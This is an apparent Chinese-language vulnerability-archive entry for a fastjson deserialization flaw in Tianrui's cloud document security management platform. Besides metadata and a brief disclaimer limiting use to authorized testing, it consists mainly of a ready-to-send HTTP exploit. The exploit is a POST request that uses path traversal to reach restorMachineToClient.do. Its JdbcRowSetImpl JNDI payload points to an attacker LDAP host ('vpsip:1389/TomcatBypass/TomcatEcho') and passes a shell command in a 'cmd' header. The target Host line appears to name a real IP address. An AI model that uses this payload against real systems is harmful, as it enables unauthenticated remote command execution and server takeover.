---
title: 厦门天锐科技股份有限公司天锐绿盘云文档安全管理平台存在fastjson反序列化漏洞
cve: ''
severity: 高危
type: 远程命令执行
vendor: 天锐绿盾
product: 天锐绿盘云文档安全管理平台
published: '2025-08-01'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9838.html
biupoc_url: https://poc.biu.life/ti/3wQFwUU7B3QGy9yIN9y5MjLkCzMv39G4Z5FDobZPrRQfSAuTJOhVvqYbk-sDr0Hw1WHWQYhMwYvx5l4E3WE6Nsln8kxdZOOHY87AN6dEJS_MwMQ0rqx4F5MT5iw6ya1ESyGAAxT2p7PV-txWqXhiesM10UMp7P1kzViwhskbjWJnTYUkFgg
references:
- https://ddpoc.com/DVB-2025-10076.html
- https://ddpoc.com/DVB-2025-10159.html
- https://47.114.112.33/DVB-2025-9838.html
- https://ddpoc.com/DVB-2025-9888.html
- https://github.com/1424306324
- https://www.gm7.org/archives/32778
---

# 厦门天锐科技股份有限公司天锐绿盘云文档安全管理平台存在fastjson反序列化漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3wQFwUU7B3QGy9yIN9y5MjLkCzMv39G4Z5FDobZPrRQfSAuTJOhVvqYbk-sDr0Hw1WHWQYhMwYvx5l4E3WE6Nsln8kxdZOOHY87AN6dEJS_MwMQ0rqx4F5MT5iw6ya1ESyGAAxT2p7PV-txWqXhiesM10UMp7P1kzViwhskbjWJnTYUkFgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：远程命令执行
- **影响产品**：天锐绿盘云文档安全管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

厦门天锐科技股份有限公司天锐绿盘云文档安全管理平台存在fastjson反序列化漏洞，未经授权的攻击者可通过该漏洞获取服务器权限。

## PoC

```http
POST /lddsm/service/../ldfbsnodeDocumentController/restorMachineToClient.do HTTP/1.1
Host: 183.242.32.10:8180
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.21 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.21
Accept-Encoding: gzip, deflate
Accept: */*
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
cmd: dir

diskMatch={"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://vpsip:1389/TomcatBypass/TomcatEcho","autoCommit":true}}&sourceUmId=1&destUmId=1
```

独立文件：[`pocs/2025/2025_厦门天锐科技股份有限公司天锐绿盘云文档安全管理平台存在fastjson反序列化漏洞.http`](../../pocs/2025/2025_厦门天锐科技股份有限公司天锐绿盘云文档安全管理平台存在fastjson反序列化漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9838.html
- https://ddpoc.com/DVB-2025-10076.html
- https://ddpoc.com/DVB-2025-10159.html
- https://47.114.112.33/DVB-2025-9838.html
- https://ddpoc.com/DVB-2025-9888.html
- https://github.com/1424306324
- https://www.gm7.org/archives/32778
